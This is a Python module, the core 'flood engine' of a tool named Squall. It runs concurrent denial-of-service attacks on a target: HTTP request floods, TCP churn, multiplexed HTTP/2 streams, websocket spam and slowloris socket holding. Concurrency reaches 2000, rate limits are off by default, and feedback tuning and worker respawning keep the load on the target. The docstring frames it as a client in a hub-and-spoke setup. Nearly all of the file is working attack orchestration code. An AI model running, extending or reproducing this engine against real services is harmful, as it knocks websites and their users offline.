"""The rebuilt flood engine — the centrepiece of Squall.

The classic hub-and-spoke client ran *N threads, each a bare
``while not expired: request()`` loop*. It had no rate limit, no
adaptivity, no backpressure and no metrics — and its H2RESET
re-established TLS+h2 per request. The engine here adds all four:

1. **Bounded worker pool** — concurrency is a fixed pool of asyncio tasks per
   attack, not "however many tasks a command happened to spawn".
2. **Token-bucket rate limiter** (:class:`TokenBucket`) per attack: ``rate``
   req/s (``0`` = unlimited); requests *wait for a token* instead of
   hammering the target as fast as sockets allow.
3. **AIMD adaptive concurrency** (:class:`AdaptiveWindow`): a per-target
   in-flight window that grows additively (+1, up to a max) on success /
   low latency and shrinks multiplicatively (×0.5, floor 1) on
   timeout / error / latency spike. The live window is exposed via
   ``Engine.list_attacks()`` and the METRICS ``concurrency`` gauge.
4. **Backpressure** — a bounded ticket queue between the dispatcher and the
   workers; ``on_full = "shed" | "block"`` decides what happens when it
   fills (``shed`` counts dropped requests).

Multiple attacks run concurrently on one client. Methods come from the
registry (:mod:`client.engine.methods`) and are either *per-request* (the
engine loops them: HTTP methods, TCP churn, single packets) or *persistent*
(the method owns its own admission loop and records per request unit:
multiplexed H2 streams, websocket messages, held slowloris sockets).
"""
from __future__ import annotations

import asyncio
import inspect
import time
import uuid
from dataclasses import dataclass, field
from typing import Any, Callable, Optional

from core import MetricsSnapshot, get_logger

from .methods import AttackContext, MethodSpec, get_method, parse_target
from .metrics import AttackMetrics


# --------------------------------------------------------------------------- #
# Rate limiting + adaptivity primitives
# --------------------------------------------------------------------------- #
class TokenBucket:
    """Async token-bucket limiter. ``rate <= 0`` means unlimited.

    Tokens refill continuously at ``rate`` per second up to ``capacity``
    (burst); ``acquire`` waits until a token is available.
    """

    __slots__ = ("rate", "capacity", "_tokens", "_ts", "_lock")

    def __init__(self, rate: float, burst: Optional[float] = None):
        self.rate = float(rate)
        self.capacity = float(burst) if burst else max(self.rate, 1.0)
        self._tokens = self.capacity
        self._ts = time.monotonic()
        self._lock = asyncio.Lock()

    async def acquire(self, stop: Optional[asyncio.Event] = None) -> None:
        if self.rate <= 0:
            return
        while True:
            async with self._lock:
                now = time.monotonic()
                self._tokens = min(
                    self.capacity, self._tokens + (now - self._ts) * self.rate
                )
                self._ts = now
                if self._tokens >= 1.0:
                    self._tokens -= 1.0
                    return
                wait = (1.0 - self._tokens) / self.rate
            if stop is not None and stop.is_set():
                return
            await asyncio.sleep(wait)


class AdaptiveWindow:
    """AIMD in-flight window (additive increase, multiplicative decrease).

    * success + latency at/below the EMA → ``current += 1`` (≤ ``maximum``)
    * latency spike (> ``spike_factor`` × EMA) → ``current = current // 2``
    * failure / timeout → ``current = current // 2`` (floor ``minimum``)

    ``acquire``/``release`` gate how many request units are in flight;
    ``note`` is the AIMD feedback fed by every recorded request.
    """

    def __init__(
        self,
        initial: int = 1,
        minimum: int = 1,
        maximum: int = 2000,
        spike_factor: float = 2.0,
    ):
        self.current = max(minimum, min(int(initial), maximum))
        self.minimum = minimum
        self.maximum = maximum
        self.spike_factor = spike_factor
        self.inflight = 0
        self._ema = 0.0
        self._cond = asyncio.Condition()

    async def acquire(self, stop: Optional[asyncio.Event] = None) -> bool:
        """Wait for a free slot; False if *stop* fired while waiting."""
        async with self._cond:
            while self.inflight >= self.current:
                if stop is not None and stop.is_set():
                    return False
                try:
                    await asyncio.wait_for(self._cond.wait(), timeout=0.25)
                except asyncio.TimeoutError:
                    pass  # re-check stop / window
            self.inflight += 1
            return True

    async def release(self) -> None:
        async with self._cond:
            if self.inflight > 0:
                self.inflight -= 1
            self._cond.notify()

    def note(self, ok: bool, latency_ms: float) -> None:
        """AIMD feedback from one completed request unit."""
        if ok:
            if self._ema > 0 and latency_ms > self._ema * self.spike_factor:
                # latency spike → multiplicative decrease
                self.current = max(self.minimum, int(self.current * 0.5))
            elif self._ema > 0 and latency_ms <= self._ema * 1.25:
                # success at/below typical latency → additive increase
                self.current = min(self.maximum, self.current + 1)
            self._ema = (
                latency_ms if self._ema <= 0 else 0.9 * self._ema + 0.1 * latency_ms
            )
        else:
            self.current = max(self.minimum, int(self.current * 0.5))
            self._ema = 0.0

    def wake(self) -> None:
        """Best-effort wake of waiters (stop path); they also time out."""
        try:
            self._cond.notify_all()
        except RuntimeError:
            pass


class ResourceCache:
    """Per-attack lazy resources (aiohttp sessions, h2 pools) + cleanup."""

    def __init__(self, logger=None):
        self._values: dict[str, Any] = {}
        self._locks: dict[str, asyncio.Lock] = {}
        self._closers: dict[str, Callable[[], Any]] = {}
        self._logger = logger

    async def get(self, name: str, factory: Callable[[], Any], closer=None):
        if name in self._values:
            return self._values[name]
        lock = self._locks.setdefault(name, asyncio.Lock())
        async with lock:
            if name in self._values:
                return self._values[name]
            value = factory()
            if inspect.isawaitable(value):
                value = await value
            self._values[name] = value
            if closer is not None:
                self._closers[name] = closer
            return value

    async def discard(self, name: str) -> None:
        """Drop a cached resource (closing it first) so the next ``get``
        recreates it — used when a shared connection dies mid-attack."""
        # Same per-name lock ``get`` serialises on: without it two workers
        # seeing a dead resource could each close-and-recreate it, leaking
        # one copy (the h2 pool ping-pong).
        lock = self._locks.setdefault(name, asyncio.Lock())
        async with lock:
            closer = self._closers.pop(name, None)
            value = self._values.pop(name, None)
            if closer is not None and value is not None:
                try:
                    out = closer(value)
                    if inspect.isawaitable(out):
                        await out
                except Exception:
                    if self._logger:
                        self._logger.debug("resource discard failed", exc_info=True)

    async def close(self) -> None:
        closers, self._closers = self._closers, {}
        values, self._values = self._values, {}
        for name, closer in closers.items():
            try:
                out = closer(values.get(name))
                if inspect.isawaitable(out):
                    await out
            except Exception:
                if self._logger:
                    self._logger.debug("resource close failed", exc_info=True)


# --------------------------------------------------------------------------- #
# Attack spec + state
# --------------------------------------------------------------------------- #
@dataclass
class AttackSpec:
    """One attack: method, target, duration, concurrency, rate, options."""

    method: str = "GET"
    target: str = ""
    duration: float = 0.0          # seconds; 0 = run until stopped
    concurrency: int = 0           # 0 = engine default
    rate: float = 0.0              # req/s; 0 = unlimited
    options: dict = field(default_factory=dict)
    attack_id: str = ""            # generated when empty
    on_full: str = ""              # shed|block; "" = engine default
    queue_size: int = 0            # 0 = engine default


class Attack:
    """Live state of one running (or finished) attack."""

    def __init__(
        self,
        spec: AttackSpec,
        method_spec: MethodSpec,
        *,
        default_concurrency: int,
        max_concurrency: int,
        queue_size: int,
        on_full: str,
        request_timeout_s: float,
        logger=None,
    ):
        self.spec = spec
        self.attack_id = spec.attack_id
        self.method_spec = method_spec
        self.target = parse_target(spec.target)
        self.duration = float(spec.duration or 0)
        self.concurrency = max(
            1, min(int(spec.concurrency or default_concurrency), max_concurrency)
        )
        self.rate = float(spec.rate or 0)
        self.options = dict(spec.options or {})
        self.on_full = (spec.on_full or on_full or "shed").lower()
        if self.on_full not in ("shed", "block"):
            self.on_full = "shed"
        self.queue_size = int(spec.queue_size or queue_size)
        self.request_timeout = float(self.options.get("timeout", request_timeout_s))
        self.metrics = AttackMetrics(
            attack_id=self.attack_id, method=method_spec.name, target=spec.target
        )
        self.bucket = TokenBucket(self.rate)
        self.window = AdaptiveWindow(
            initial=self.concurrency, minimum=1, maximum=max_concurrency
        )
        self.stop = asyncio.Event()
        self.stop_requested = False
        self.finished = False
        self.inflight = 0
        self.queue: asyncio.Queue = asyncio.Queue(maxsize=self.queue_size)
        self.resources = ResourceCache(logger=logger)
        self.started_ts = time.time()
        self.done: Optional[asyncio.Future] = None  # set by Engine.start
        self.tasks: list[asyncio.Task] = []


# --------------------------------------------------------------------------- #
# The engine
# --------------------------------------------------------------------------- #
class Engine:
    """Manages multiple concurrent attacks on one client.

    ``start(spec) -> attack_id`` launches an attack on the running event
    loop; ``stop(attack_id)`` ends it early; ``list_attacks()`` exposes
    every attack with its live AIMD window; ``get_metrics(attack_id)``
    builds a ``core.MetricsSnapshot`` on demand.
    """

    def __init__(
        self,
        *,
        default_concurrency: int = 100,
        max_concurrency: int = 2000,
        queue_size: int = 10000,
        on_full: str = "shed",
        metrics_interval_s: float = 2.0,
        request_timeout_s: float = 10.0,
        logger=None,
    ):
        self.default_concurrency = int(default_concurrency)
        self.max_concurrency = int(max_concurrency)
        self.queue_size = int(queue_size)
        self.on_full = on_full
        self.metrics_interval_s = float(metrics_interval_s)
        self.request_timeout_s = float(request_timeout_s)
        self.logger = logger or get_logger("client.engine")
        self.attacks: dict[str, Attack] = {}

    # -- public API ---------------------------------------------------------- #
    def start(self, spec: AttackSpec) -> str:
        """Launch *spec*; returns the attack id. Needs a running event loop."""
        if not spec.attack_id:
            spec.attack_id = f"att-{uuid.uuid4().hex[:8]}"
        if spec.attack_id in self.attacks:
            raise ValueError(f"attack {spec.attack_id!r} already exists")
        method_spec = get_method(spec.method.upper())
        try:
            loop = asyncio.get_running_loop()
        except RuntimeError:
            # start() is async-only (see docstring); the old
            # get_event_loop() fallback hit the 3.12+ implicit-creation
            # deprecation and never fired in practice (every caller runs
            # inside the worker's loop).
            raise RuntimeError(
                "Engine.start() needs a running event loop") from None
        attack = Attack(
            spec,
            method_spec,
            default_concurrency=self.default_concurrency,
            max_concurrency=self.max_concurrency,
            queue_size=self.queue_size,
            on_full=self.on_full,
            request_timeout_s=self.request_timeout_s,
            logger=self.logger,
        )
        attack.done = loop.create_future()
        self.attacks[attack.attack_id] = attack
        self.logger.info(
            f"attack {attack.attack_id} start: method={method_spec.name} "
            f"target={spec.target} "
            f"duration={attack.duration or 'inf'} "
            f"concurrency={attack.concurrency} rate={attack.rate or 'unlimited'}"
        )
        attack.tasks = [loop.create_task(self._run(attack))]
        return attack.attack_id

    def stop(self, attack_id: str) -> bool:
        attack = self.attacks.get(attack_id)
        if attack is None or attack.finished:
            return False
        attack.stop_requested = True
        attack.stop.set()
        attack.window.wake()
        return True

    def stop_all(self) -> None:
        for attack in list(self.attacks.values()):
            if not attack.finished:
                self.stop(attack.attack_id)

    def attack_running(self, attack_id: str) -> bool:
        attack = self.attacks.get(attack_id)
        return bool(attack and not attack.finished)

    def get_attack(self, attack_id: str) -> Optional[Attack]:
        return self.attacks.get(attack_id)

    def get_metrics(self, attack_id: str) -> MetricsSnapshot:
        attack = self.attacks[attack_id]
        persistent = attack.method_spec.persistent
        inflight = (
            attack.window.inflight if persistent else attack.inflight
        )
        queue_depth = 0 if persistent else attack.queue.qsize()
        return attack.metrics.snapshot(
            started_ts=attack.started_ts,
            inflight=inflight,
            queue_depth=queue_depth,
            concurrency=attack.window.current,
        )

    def list_attacks(self) -> list[dict]:
        out = []
        for attack in self.attacks.values():
            persistent = attack.method_spec.persistent
            out.append(
                {
                    "attack_id": attack.attack_id,
                    "method": attack.method_spec.name,
                    "target": attack.spec.target,
                    "running": not attack.finished,
                    "started_ts": attack.started_ts,
                    "duration": attack.duration,
                    "concurrency": attack.concurrency,
                    "rate": attack.rate,
                    "window": attack.window.current,
                    "inflight": (
                        attack.window.inflight if persistent else attack.inflight
                    ),
                    "queue_depth": (
                        0 if persistent else attack.queue.qsize()
                    ),
                    "on_full": attack.on_full,
                    "sent": attack.metrics.sent,
                    "shed": attack.metrics.shed,
                }
            )
        return out

    def remove(self, attack_id: str) -> None:
        self.attacks.pop(attack_id, None)

    async def wait(self, attack_id: str, timeout: Optional[float] = None):
        """Await an attack's completion; returns its final snapshot."""
        attack = self.attacks.get(attack_id)
        if attack is None:
            return None  # already removed — nothing left to await
        fut = attack.done
        if timeout is not None:
            await asyncio.wait_for(asyncio.shield(fut), timeout=timeout)
        else:
            await fut
        return self.get_metrics(attack_id)

    # -- internals ------------------------------------------------------------- #
    async def _run(self, attack: Attack) -> None:
        try:
            if attack.method_spec.persistent:
                await self._run_persistent(attack)
            else:
                await self._run_per_request(attack)
        except asyncio.CancelledError:
            raise
        except Exception as exc:  # pragma: no cover — defensive
            self.logger.error(f"attack {attack.attack_id} crashed: {exc!r}")
        finally:
            attack.finished = True
            await attack.resources.close()
            if attack.done is not None and not attack.done.done():
                attack.done.set_result(None)
            m = attack.metrics
            self.logger.info(
                f"attack {attack.attack_id} done: sent={m.sent} ok={m.ok} "
                f"error={m.error} timeout={m.timeout} shed={m.shed}"
            )

    async def _duration_timer(self, attack: Attack) -> None:
        if attack.duration > 0:
            try:
                await asyncio.wait_for(attack.stop.wait(), timeout=attack.duration)
            except asyncio.TimeoutError:
                attack.stop.set()

    def _make_ctx(self, attack: Attack) -> AttackContext:
        persistent = attack.method_spec.persistent

        ctx = AttackContext(
            attack_id=attack.attack_id,
            method=attack.method_spec.name,
            target=attack.target,
            options=attack.options,
            stop=attack.stop,
            window=attack.window,
            bucket=attack.bucket,
            metrics=attack.metrics,
            resources=attack.resources,
            concurrency=attack.concurrency,
            record=None,  # bound right below so ``record`` can close over ctx
        )

        def record(
            latency_ms: Optional[float] = None,
            ok: bool = True,
            bytes_in: int = 0,
            bytes_out: int = 0,
            timed_out: bool = False,
            units: int = 1,
        ) -> None:
            ctx._recorded = True
            ms = latency_ms if latency_ms is not None else ctx.elapsed_ms
            if persistent:
                # persistent methods own their request units
                # (``units`` lets burst-looped methods count K datagrams in
                # one record instead of one record per datagram)
                for _ in range(max(1, int(units))):
                    attack.metrics.note_sent()
            attack.metrics.note_result(
                ok=ok,
                timed_out=timed_out,
                latency_ms=ms,
                bytes_in=bytes_in,
                bytes_out=bytes_out,
                units=units,
            )
            for _ in range(max(1, int(units))):
                attack.window.note(ok, ms)

        ctx.record = record
        return ctx

    async def _invoke(self, fn, ctx: AttackContext, attack: Attack):
        """Run one per-request method call; returns (ok, timed_out)."""
        timeout = float(ctx.options.get("timeout", attack.request_timeout))
        ctx.elapsed_ms = 0.0
        ctx.ok = True
        ctx.error = None
        t0 = time.perf_counter()
        try:
            await asyncio.wait_for(fn(ctx), timeout=timeout)
            return True, False
        except asyncio.TimeoutError:
            return False, True
        except asyncio.CancelledError:
            raise
        except Exception as exc:
            ctx.error = exc
            self.logger.debug(f"[{attack.attack_id}] {ctx.method} error: {exc!r}")
            return False, False
        finally:
            ctx.elapsed_ms = (time.perf_counter() - t0) * 1000.0

    # -- per-request path ------------------------------------------------------ #
    async def _run_per_request(self, attack: Attack) -> None:
        fn = attack.method_spec.fn
        loop = asyncio.get_running_loop()

        async def worker() -> None:
            while not attack.stop.is_set():
                # 1. backpressure: take a ticket from the bounded queue
                try:
                    await asyncio.wait_for(attack.queue.get(), timeout=0.2)
                except asyncio.TimeoutError:
                    continue
                if attack.stop.is_set():
                    attack.queue.task_done()
                    break
                # 2. AIMD window: wait for a free in-flight slot
                if not await attack.window.acquire(attack.stop):
                    attack.queue.task_done()
                    continue
                # 3. token bucket: wait for a rate token
                await attack.bucket.acquire(attack.stop)
                if attack.stop.is_set():
                    await attack.window.release()
                    attack.queue.task_done()
                    continue
                # 4. run one request
                ctx = self._make_ctx(attack)
                attack.inflight += 1
                attack.metrics.note_sent()
                ok, timed_out = await self._invoke(fn, ctx, attack)
                attack.inflight -= 1
                if not ctx._recorded:
                    ctx.record(latency_ms=None, ok=ok, timed_out=timed_out)
                await attack.window.release()
                attack.queue.task_done()

        async def dispatcher() -> None:
            n = 0
            # Soft high-water mark: keep a bounded backlog of *wanted* work
            # without parking the whole queue capacity against one slow
            # target. Past the high-water mark, ``shed`` counts demand the
            # workers cannot keep up with (one count per throttled tick) and
            # ``block`` simply waits — shed used to fire only when the queue
            # was 100% full, i.e. almost never.
            hw = min(attack.queue_size, max(4 * attack.concurrency, 32))
            while not attack.stop.is_set():
                if attack.queue.qsize() >= hw:
                    if attack.on_full == "shed":
                        attack.metrics.note_shed()
                    await asyncio.sleep(0.002)
                    continue
                await attack.queue.put(n)
                n += 1
                await asyncio.sleep(0)

        timer = loop.create_task(self._duration_timer(attack))
        disp = loop.create_task(dispatcher())
        workers = [loop.create_task(worker()) for _ in range(attack.concurrency)]
        await timer
        await disp
        await asyncio.gather(*workers, return_exceptions=True)

    # -- persistent path ------------------------------------------------------- #
    async def _run_persistent(self, attack: Attack) -> None:
        fn = attack.method_spec.fn
        loop = asyncio.get_running_loop()

        async def worker() -> None:
            ctx = self._make_ctx(attack)
            try:
                await fn(ctx)
            except asyncio.CancelledError:
                raise
            except Exception as exc:
                self.logger.debug(
                    f"persistent worker error ({attack.attack_id}): {exc!r}"
                )

        async def supervisor() -> None:
            """Spawn/cancel workers to track min(concurrency, AIMD window)."""
            spawned: list[asyncio.Task] = []
            active: list[asyncio.Task] = []
            try:
                while not attack.stop.is_set():
                    # Reap workers that exited on their own (target closed
                    # the connection, the method returned early) so they are
                    # respawned — otherwise a persistent method that dies
                    # once would silently stop attacking for good.
                    active = [t for t in active if not t.done()]
                    target_n = min(attack.concurrency, attack.window.current)
                    while len(active) < target_n:
                        task = loop.create_task(worker())
                        spawned.append(task)
                        active.append(task)
                    while len(active) > target_n:
                        active.pop().cancel()
                    await asyncio.sleep(0.25)
            finally:
                for task in active:
                    task.cancel()
                await asyncio.gather(*active, return_exceptions=True)
                pending = [t for t in spawned if not t.done()]
                for task in pending:
                    task.cancel()
                if pending:
                    await asyncio.gather(*pending, return_exceptions=True)

        timer = loop.create_task(self._duration_timer(attack))
        sup = loop.create_task(supervisor())
        await timer
        await sup
